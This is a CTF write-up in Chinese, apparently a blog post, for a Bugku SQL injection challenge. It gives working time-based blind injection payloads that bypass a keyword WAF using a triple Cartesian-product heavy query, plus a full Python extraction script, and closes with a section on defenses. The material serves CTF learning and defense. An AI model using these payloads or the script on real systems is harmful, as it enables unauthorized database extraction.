---
title: bugku 你真的懂sql? WP
date: 2026-11-30 14:07:01
categories:
  - CTF
tags:
  - SQL注入
  - 时间盲注
  - WAF绕过
  - Bugku
---

这题名字起得很劝退，但拆开看就三件事：**找到登录口 → 发现注入能执行但登录过不去 → 换一种不叫 sleep 的延时方式做盲注**。

<!-- more -->

## 一、题目信息

| 项目 | 内容 |
|---|---|
| 平台 | Bugku CTF |
| 题目 | 你真的懂sql注入吗（WEB，30 分） |
| 作者 | madm4n |
| 靶机 | `http://<靶机IP>:<端口>` |
| flag 格式 | `flag{}` |

## 二、踩坑记录（先说我绕的弯路）

1. **一上来就扫目录**，结果直接吃了个 IP 封禁。这题 WAF 对扫描/高频特别敏感，评论区原话是"怎么一扫描网页地址就禁我的ip，我怎么做题的"。教训：手动低速试探，别上扫描器。
2. **以为用户名是 admin**，试了半天登录失败。实际测试账号是 `test`（首页那句"开发者忘记删除测试账号了。。"就是提示）。
3. **`test' -- -` 注释掉密码，还是"登录失败"**。一度以为注入点不存在，实际上是注入了但过不了认证——这两件事是分开的。
4. **`sleep(3)` 直接被拦**，页面秒回"检测到基于时间延迟注入攻击"，`benchmark`、`extractvalue`、`updatexml` 同样待遇。

## 三、信息收集：入口在哪

### 3.1 先读首页

首页只有一个极简响应：

```
开发者忘记删除测试账号了。。
```

这句话信息量不小：明确告诉你"有账号体系"，也就意味着有登录页；而且这种自定义文案说明路由是手写的，不是默认页。

响应头还把手脚露了：

```
Server: Werkzeug/3.1.8 Python/3.11.15
```

Flask + Werkzeug，后台路径基本就那几种写法。

### 3.2 按框架习惯猜，跟 302 走

顺序是：先访问 `/admin`，如果返回 302 就跟着 `Location` 头走；跳到哪，登录口就在哪。这是顺着框架行为找，不是盲扫。

| 猜测路径 | 说明 |
|---|---|
| `/login` | 用户端登录 |
| `/admin` | 后台首页，通常带 `login_required`，未登录 302 到 `/admin/login` |
| `/admin/login` | 后台登录页，最常见 |
| `/admin/index` | 登录后的后台首页 |

坦白讲，我这次是**直接看到评论区有人写了 `靶机/admin/login`** 才一步到位的，并没有真的去猜 302。第一个解题的人大概率就是手工猜 `/admin` 猜出来的，然后分享在评论区。

### 3.3 找入口的纪律

这题 WAF 对高频请求极敏感，`dirsearch`/`dirb` 默认几十线程，扫两下就封 IP。真要用也只能手工小字典 + 每次间隔 1 秒以上。说到底，**这题的难点从来不在找入口**，别在这儿把 IP 搭进去。

### 3.4 怎么确认"就是它"

三条同时满足才算确认：

1. **返回的是登录表单**：`<title>Login</title>`、`<form action="/admin/login" method="post">`、两个输入框 `username`/`password`——是能用的登录页，不是提示页。
2. **参数名对得上**：`name="username"`、`name="password"`，这是后面构造 POST 的前提。
3. **失败响应稳定且短**：错误凭据返回 4 字节 `登录失败`，长度固定、无回显——这也是后面判断"只能盲注"的依据。

顺带一提，表单里有个 `<input type="pasword">`（少了 s），手写笔误，说明后台是作者自己撸的，不是什么成熟框架。

## 四、确认注入点：能注入，但登不进去

登录请求：

```
POST /admin/login
username=test&password=x
```

返回 `登录失败`，长度 4 字节。**没有任何回显**，注定是盲注的活儿。

先试注释符闭合：

```
test' -- -
```

还是"登录失败"。注意这里别急着下结论，用**时间差**去证明语句到底执行没执行——在 payload 里塞一个必然为真的重查询，看耗时：

```sql
-- 真条件
test' and 1=1 and (select count(*) from information_schema.tables a,information_schema.tables b,information_schema.tables c)-- -
-- 假条件
test' and 1=2 and (select count(*) from information_schema.tables a,information_schema.tables b,information_schema.tables c)-- -
```

实测：

| 条件 | 耗时 |
|---|---|
| `1=1` | 约 2.4s |
| `1=2` | 约 0.1s |
| 普通 `test` | 约 0.75s |

真值明显变慢 → **用户名处的单引号闭合注入确实执行了**。

那为什么登不进去？因为**密码大概率不在同一条 SQL 里校验**，而是查出用户行之后，在 Python 层用 `check_password_hash` 做比对。根据行为反推，代码大概长这样（示意，非原码）：

```python
row = db.execute("select * from users where username='%s'" % username).fetchone()
if row and check_password_hash(row["password"], password):
    session["user"] = row["username"]
```

`test' -- -` 把后面的密码条件注释掉，SQL 确实返回了 test 那一行，但 Python 拿你随便填的密码去比哈希，比不过 → 依旧"登录失败"。

**这就是这题的第一个"你真的懂"考点：注入点存在 ≠ 能登录。** 能影响 SQL，不代表能穿过应用层的认证逻辑。所以只能老老实实盲注把 flag 读出来。

## 五、摸 WAF 黑名单

手动发几条，看谁能正常执行、谁被点名：

| payload | 响应 |
|---|---|
| `test' and 1=1-- -` | 正常执行（约 0.75s） |
| `test' and sleep(3)-- -` | `检测到基于时间延迟注入攻击` |
| `test' and benchmark(1000000,md5(1))-- -` | `检测到基于时间延迟注入攻击` |
| `test'/**/and/**/sleep(3)-- -` | `检测到基于时间延迟注入攻击` |
| `test' and extractvalue(1,concat(0x7e,version()))-- -` | 被拦 |
| `test' and updatexml(1,concat(0x7e,version()),1)-- -` | 被拦 |

结论：**WAF 摁的是"招牌关键词"**——`sleep`、`benchmark`、`extractvalue`、`updatexml`，连注释拆词都不管用（说明它做了去注释归一化）。而 `and`、`select`、`substr`、`ascii`、注释符都还活着。

于是思路很清楚：**换一种不靠关键词、但同样拖时间的查询**。

## 六、绕过：三重笛卡尔积当"秒表"

`information_schema.tables` 本身就是个大视图（实例里有多少张表、多少列、多少索引，它就有多少行，通常几百行量级）。三张自连接做笛卡尔积，行数是三次方——几千万条组合，`count(*)` 一遍下来稳定耗时 2 秒多。

```sql
(select count(*) from information_schema.tables a,
                        information_schema.tables b,
                        information_schema.tables c)
```

完整注入句式（实测原串，直接可用）：

```
test' and ( 条件 ) and (select count(*) from information_schema.tables a,information_schema.tables b,information_schema.tables c)-- -
```

判据：

- 条件为 **真** → 继续算笛卡尔积 → **约 2.3~2.6s**
- 条件为 **假** → `AND` 短路 → **约 0.1s**，直接返回

差距足够大，阈值设在 1.2s 完全够用，不用怕网络抖动。

## 七、时序判据校准

正式跑之前先校几发，确认信号干净：

| 条件 | 耗时 | 判定 |
|---|---|---|
| `1=1` | 2.45s | 真 |
| `1=2` | 0.12s | 假 |
| `substr((select flag from flag limit 1),1,1)='f'` | 2.30s | 真 → flag 表存在且首字符是 f |

第三条同时干了三件事：确认表名 `flag`、列名 `flag` 存在，确认 `substr/select/limit` 没被拦，确认首字符。

## 八、逐字符提取：length + 二分 ascii

先拿长度，再逐位取：

```sql
-- 长度二分
test' and (length((select flag from flag limit 1)) > 19) and <CART>-- -
-- 逐位二分（第 13 位）
test' and (ascii(substr((select flag from flag limit 1),13,1)) > 100) and <CART>-- -
```

为什么用 `ascii()` 再二分，而不是直接 `='a'` 猜？可打印字符 32~126 共 95 个，二分每字符最多 7 次请求（log2(95) ≈ 6.6）；逐字符比对平均要 47 次。38 位 × 7 ≈ 260 次请求，整体十来分钟。

## 九、完整脚本（单文件、零依赖、单线程）

```python
# -*- coding: utf-8 -*-
# Bugku 你真的懂sql注入吗 —— 三重笛卡尔积时间盲注
import urllib.request, urllib.parse, time, sys

URL  = "http://<靶机IP>:<端口>/admin/login"   # 靶机重启后改这里
CART = ("(select count(*) from information_schema.tables a,"
        "information_schema.tables b,information_schema.tables c)")
SLOW  = 1.2          # 耗时 > 1.2s 判定为"条件为真"
FLAG  = "(select flag from flag limit 1)"

def ask(cond, tries=5):
    """True=条件真  False=条件假  None=多次都异常"""
    q = "test' and (%s) and %s-- -" % (cond, CART)
    for _ in range(tries):
        data = urllib.parse.urlencode({"username": q, "password": "x"}).encode()
        t0 = time.time()
        try:
            body = urllib.request.urlopen(
                urllib.request.Request(URL, data=data), timeout=60
            ).read().decode("utf-8", "replace")
        except Exception:
            time.sleep(1)
            continue
        if body.startswith("检测到"):   # 被 WAF 拦了，歇一下重发
            time.sleep(1)
            continue
        return time.time() - t0 > SLOW
    return None

def safe(cond):
    while True:
        r = ask(cond)
        if r is not None:
            return r
        time.sleep(2)

def get_len():
    lo, hi = 1, 100
    while lo < hi:
        mid = (lo + hi) // 2
        if safe("length(%s) > %d" % (FLAG, mid)):
            lo = mid + 1
        else:
            hi = mid
    return lo

def get_ch(pos):
    lo, hi = 32, 126
    while lo < hi:
        mid = (lo + hi) // 2
        if safe("ascii(substr(%s,%d,1)) > %d" % (FLAG, pos, mid)):
            lo = mid + 1
        else:
            hi = mid
    return chr(lo)

if __name__ == "__main__":
    n = get_len()
    print("length =", n)
    out = ""
    for i in range(1, n + 1):
        out += get_ch(i)
        print("%2d -> %s" % (i, out))
        if out.endswith("}"):
            break
    print("\nFLAG =", out)
```

运行输出（节选）：

```
length = 38
 1 -> f
 2 -> fl
 ...
38 -> flag{************}

FLAG = flag{************}
```

## 十、结果

```
flag{************}
```

长度 38：`flag{` + 32 位十六进制 + `}`。

---

# 原理深挖

## 1. SQL 注入到底是怎么发生的

一句话：**数据被当成了代码**。后端把用户输入直接拼进 SQL 字符串，数据库解析时无法区分"这是用户给的值"还是"这是程序写的语法"，于是引号一闭合，后面的字符就变成了语句结构。

本题拼接点（推测）：

```sql
select * from users where username='<输入>'
```

输入 `test' and 1=1-- -` 之后实际执行的是：

```sql
select * from users where username='test' and 1=1-- -'
```

`'` 闭合字符串，`and 1=1` 成为合法谓词，`-- ` 把尾巴注释掉。**这就是"字符型注入"的定性：需要闭合引号，注释符负责抹掉残余。**

## 2. 为什么"注入生效"和"登录成功"是两件事

这是分层架构带来的必然结果：

- **SQL 层**只负责"查出满足条件的用户行"
- **应用层**另外做密码校验、角色判断、会话签发

当密码不走 SQL（比如存的是 bcrypt 哈希，用 Python 的 `check_password_hash` 比），你在 SQL 里怎么折腾都只能改变"取到哪一行"，**改变不了"密码对不对"这个由代码决定的判断**。

所以判断注入是否生效，不能只看页面成败，要看**副作用**——时间、响应长度、状态码、布尔页面的差异。这题就是靠时间。

## 3. 盲注的本质：把数据编码成可观测的物理量

盲注（Blind SQLi）分三类，差别只在"观测通道"：

| 类型 | 观测通道 | 判据 |
|---|---|---|
| 布尔盲注 | 页面内容/长度/状态码 | 两种页面状态 |
| 时间盲注 | 响应耗时 | 快 / 慢 |
| 带外（OOB） | DNS/HTTP 外连 | 有无回连 |

这题页面恒定 4 字节"登录失败"，布尔通道被堵死，只剩时间和带外。带外需要目标能出网（`load_file` 到 UNC 路径或 DNS 解析），环境不一定具备；时间盲注最通用。

**时间盲注的哲学是侧信道（side channel）：** 数据库里"flag 第 13 位是不是 x"这个事实，本身不可能直接观测；但可以把它接到一个"条件执行的重操作"上，让事实变成"这次请求花了多久"这个外部可观测量，再反推事实。信息不是被读出来的，是被**推理**出来的。

## 4. 为什么 sleep 被拦了还能"造延时"

`sleep()`、`benchmark()` 是**显式延时函数**，语义上就写着"我要睡觉"，WAF 一条正则就能摁住。但延时不是只有这一条路，**延时 = 计算代价**。凡是能让数据库多干活的查询，都能当定时器：

| 手法 | 原理 | 特点 |
|---|---|---|
| `sleep()` / `benchmark()` | 显式等待 | 最直接，最容易被拦 |
| 笛卡尔积 heavy query | 结果集爆炸，物化/扫描耗时 | 无敏感关键词，自适应机器性能 |
| `RLIKE` 灾难性回溯 | 正则回溯指数爆炸 | 吃 CPU，难预测 |
| `GET_LOCK()` | 抢锁等待 | 依赖并发环境 |
| 大表 `ORDER BY RAND()` | 全表随机排序 | 需要有大表 |

本题用第一种替代方案。`information_schema.tables` 在一般实例里几百行，三次自连接 = 几千万行组合，`count(*)` 必须真的把组合算出来，稳定 2 秒多。**它对机器性能自适应**：靶机越强耗时越短，但"真/假"之间的数量级差异始终存在，阈值可以现场校准。

## 5. 为什么"假条件"会快——AND 的短路求值

一条 `WHERE A AND B`，MySQL 从左到右求值，一旦 A 为假，整个谓词必假，B 就没必要算。这就是短路（short-circuit）。

所以 `条件 and 笛卡尔积` 的结构天然是一个开关：

- 条件真 → 必须算笛卡尔积 → 慢
- 条件假 → 直接跳过 → 快

这也是为什么假条件比普通登录请求还快（0.1s vs 0.75s）：连笛卡尔积带原本的查询都被优化掉了。

> 注意：SQL 优化器理论上可以重排谓词、把常量条件折叠掉。实测在这里短路是生效的，但写 PoC 时不要假定所有数据库/版本都保证这个顺序——真要稳，就用 `IF(cond, heavy, 0)` 或 `CASE WHEN` 把重查询放进条件分支里，而不是靠 AND 的短路。

## 6. 二分法为什么是"最优解"

每个字符取自 95 个可打印字符，均匀分布时信息量 log2(95) ≈ 6.57 比特。二分每次只回答一个"是/否"（1 比特），所以至少需要 7 次才能定位。这是信息论下界，二分正好贴着它。

| 策略 | 平均请求数/字符 |
|---|---|
| 逐字符 `='a'` 猜 | 约 47 |
| 二分 `ascii() > mid` | 7 |

38 位 × 7 ≈ 260 次请求。每次真值自带 2.4 秒延迟，等于**天然限速**——这反而成了躲 WAF 的护身符。

## 7. WAF 为什么防不住

这题的 WAF 是**黑名单 + 关键词匹配**的思路：把 `sleep`、`benchmark`、`extractvalue`、`updatexml` 这些"攻击特征词"列进去，命中就拦。它的三个结构性缺陷：

1. **语义不可枚举**：能造延时的手段有十几种，黑名单永远列不全。拦了 sleep，还有 heavy query；拦了 heavy query，还有正则回溯、锁等待。
2. **归一化之后仍有等价变形**：注释拆词、大小写、`mid`/`substring`、`ord`/`ascii`、十六进制字面量、`CHAR()` 拼接——同一个语义有无穷多种写法。
3. **不改变根本成因**：注入之所以成立，是因为代码把输入拼进了 SQL。WAF 只是在外围加了一层"看起来像攻击就拦"的过滤器，属于**缓解**，不是**修复**。

## 8. 防御视角：这题该怎么修

按危害程度排：

1. **参数化查询（根治）**：`cursor.execute("select * from users where username=%s", (username,))`。参数永远走数据通道，引号失去语法意义。这是唯一能真正消灭注入的做法。
2. **最小权限**：Web 账号只需要 `SELECT` 业务表，不该有 `FILE` 权限。本题能读 `information_schema` 是 heavy query 的前提之一。
3. **认证逻辑不要依赖 SQL 返回行**：密码哈希在应用层比对本身没错，错在"用户名查询可注入"。登录失败应统一响应、加失败次数限流，避免被当成免费的时间信道。
4. **WAF + 耗时监控**：WAF 拦关键词只能提高门槛；更有效的是对接口响应耗时做异常检测——一个登录接口突然出现稳定的 2.4 秒响应，比任何关键词都更像攻击信号。
5. **统一错误处理 + 关调试**：本题没回显错误反而增加了难度，说明"错误信息不外泄"确实有效；但同时暴露了另一个点——**响应时间也是信息**。

## 9. 考点小结

- **注入点存在 ≠ 能登录**：SQL 层和应用层是两套判断，注释闭合只能改查询结果集。
- **盲注的分类取决于观测通道**：页面被抹平了就换时间，时间是最后也最通用的信道。
- **显式延时函数被拦，就用计算代价**：heavy query 是"无关键词的时间盲注"。
- **AND 短路是天然开关**：真值慢、假值快，判据比 sleep 更干净（不受 sleep 精度和网络抖动影响）。
- **二分法贴着信息论下界**：7 次请求换 1 个字符。

## 10. 复现提醒

- 靶机有时限，过期要在题目页重新"开启/延时场景"，开启后 IP:端口可能变，改脚本顶部 `URL` 一处即可。
- 别用 sqlmap 默认参数、别扫目录：这题 WAF 对扫描和高频请求极敏感，一封就是几分钟到几十分钟。
- `-- -` 后面那个空格别丢，MySQL 的 `--` 注释必须跟空白。
- 控制台中文乱码的话，脚本里 print 全是英文，不受 GBK 影响；如果 `body.startswith("检测到")` 判断失效，改成判断响应长度更稳。
- 本文所有 payload 仅针对本题靶机，别往外扩。
